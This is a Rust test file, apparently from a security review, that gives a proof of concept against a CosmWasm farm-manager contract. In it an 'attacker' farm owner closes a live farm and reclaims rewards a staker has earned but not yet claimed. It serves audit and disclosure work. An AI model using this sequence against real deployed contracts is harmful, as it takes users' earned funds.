// Hunt reviewer B: farm-manager proofs (independent of reviewer A's files).
#![allow(clippy::unwrap_used)]
extern crate core;

use std::cell::RefCell;

use amm::farm_manager::{FarmAction, FarmParams, PositionAction, RewardsResponse};
use cosmwasm_std::{coin, Addr, Coin, Uint128};

use crate::common::suite::TestingSuite;
use crate::common::MOCK_CONTRACT_ADDR_1;

mod common;

fn lp(name: &str) -> String {
    format!("factory/{MOCK_CONTRACT_ADDR_1}/{name}.LP")
}

fn setup() -> (TestingSuite, String) {
    let lp_a = lp("a");
    let mut suite = TestingSuite::default_with_balances(vec![
        coin(1_000_000_000u128, "uom"),
        coin(1_000_000_000u128, "uusdy"),
        coin(1_000_000_000u128, lp_a.clone()),
    ]);
    suite.instantiate_default();
    (suite, lp_a)
}

fn current_epoch(suite: &mut TestingSuite) -> u64 {
    let e = RefCell::new(0u64);
    suite.query_current_epoch(|r| *e.borrow_mut() = r.unwrap().epoch.id);
    let v = *e.borrow();
    v
}

fn rewards_total(suite: &mut TestingSuite, who: &Addr) -> u128 {
    let v = RefCell::new(0u128);
    suite.query_rewards(who, |r| {
        if let Ok(RewardsResponse::RewardsResponse { total_rewards, .. }) = r {
            let s: u128 = total_rewards.iter().map(|c| c.amount.u128()).sum();
            *v.borrow_mut() = s;
        }
    });
    let x = *v.borrow();
    x
}

/// B-S18: A farm owner can reclaim rewards that stakers have already EARNED (emitted in past
/// epochs) but not yet claimed, simply by closing the farm. close_farm -> close_farms
/// (manager/commands.rs) returns `farm_asset.amount - claimed_amount` to the owner, and
/// `claimed_amount` is only incremented when a staker actually claims. Rewards emitted for past
/// epochs that a staker has not yet pulled are therefore sent back to the owner, and the staker
/// can never recover them (the farm is deleted). Farm creation is permissionless, so ANY account
/// can become a farm owner; this is not gated to a protocol-trusted role.
///
/// This is not cleared by the known-issues list, which only covers losing rewards if you don't
/// claim before a farm EXPIRES. Here the owner closes a live, non-expired farm on demand.
#[test]
fn hunt_bs18b_farm_owner_reclaims_stakers_accrued_rewards() {
    let (mut suite, lp_a) = setup();
    let attacker_owner = suite.senders[0].clone();
    let alice = suite.senders[1].clone();

    // move to a clean epoch
    for _ in 0..5 {
        suite.add_one_epoch();
    }
    let start = current_epoch(&mut suite) + 1; // farm starts next epoch

    // attacker creates a farm: 80_000 uusdy emitted over 8 epochs (10_000/epoch)
    suite.manage_farm(
        &attacker_owner,
        FarmAction::Fill {
            params: FarmParams {
                lp_denom: lp_a.clone(),
                start_epoch: Some(start),
                preliminary_end_epoch: Some(start + 8),
                curve: None,
                farm_asset: coin(80_000u128, "uusdy"),
                farm_identifier: Some("f1".to_string()),
            },
        },
        vec![coin(80_000, "uusdy"), coin(1_000, "uom")],
        |r| {
            r.unwrap();
        },
    );

    // alice stakes LP A: she is the only staker, so she earns the full emission each epoch
    suite.manage_position(
        &alice,
        PositionAction::Create {
            identifier: Some("alice".to_string()),
            unlocking_duration: 86_400,
            receiver: None,
        },
        vec![coin(1_000, &lp_a)],
        |r| {
            r.unwrap();
        },
    );

    // advance 4 epochs of emission; alice has NOT claimed yet
    for _ in 0..5 {
        suite.add_one_epoch();
    }

    // alice has substantial accrued rewards
    let accrued = rewards_total(&mut suite, &alice);
    assert!(accrued >= 30_000, "alice should have accrued rewards, got {accrued}");

    // record balances before the owner closes the farm
    let owner_before = RefCell::new(0u128);
    suite.query_balance("uusdy".to_string(), &attacker_owner, |b| {
        *owner_before.borrow_mut() = b.u128()
    });
    let alice_before = RefCell::new(0u128);
    suite.query_balance("uusdy".to_string(), &alice, |b| {
        *alice_before.borrow_mut() = b.u128()
    });

    // the owner closes the live, non-expired farm (front-running alice's claim)
    suite.manage_farm(
        &attacker_owner,
        FarmAction::Close {
            farm_identifier: "m-f1".to_string(),
        },
        vec![],
        |r| {
            r.unwrap();
        },
    );

    // the owner got the WHOLE farm asset back (claimed_amount was 0 - alice never claimed)
    let owner_after = RefCell::new(0u128);
    suite.query_balance("uusdy".to_string(), &attacker_owner, |b| {
        *owner_after.borrow_mut() = b.u128()
    });
    let refunded = *owner_after.borrow() - *owner_before.borrow();
    assert_eq!(refunded, 80_000, "owner reclaimed the entire farm, incl. alice's earned rewards");

    // alice can no longer obtain the rewards she earned: the farm is gone, claim pays 0
    suite.claim(&alice, vec![], |r| {
        // claim either succeeds paying nothing or there is nothing to claim
        let _ = r;
    });
    let alice_after = RefCell::new(0u128);
    suite.query_balance("uusdy".to_string(), &alice, |b| {
        *alice_after.borrow_mut() = b.u128()
    });
    let alice_got = *alice_after.borrow() - *alice_before.borrow();
    assert_eq!(alice_got, 0, "alice lost all her earned-but-unclaimed rewards");
}
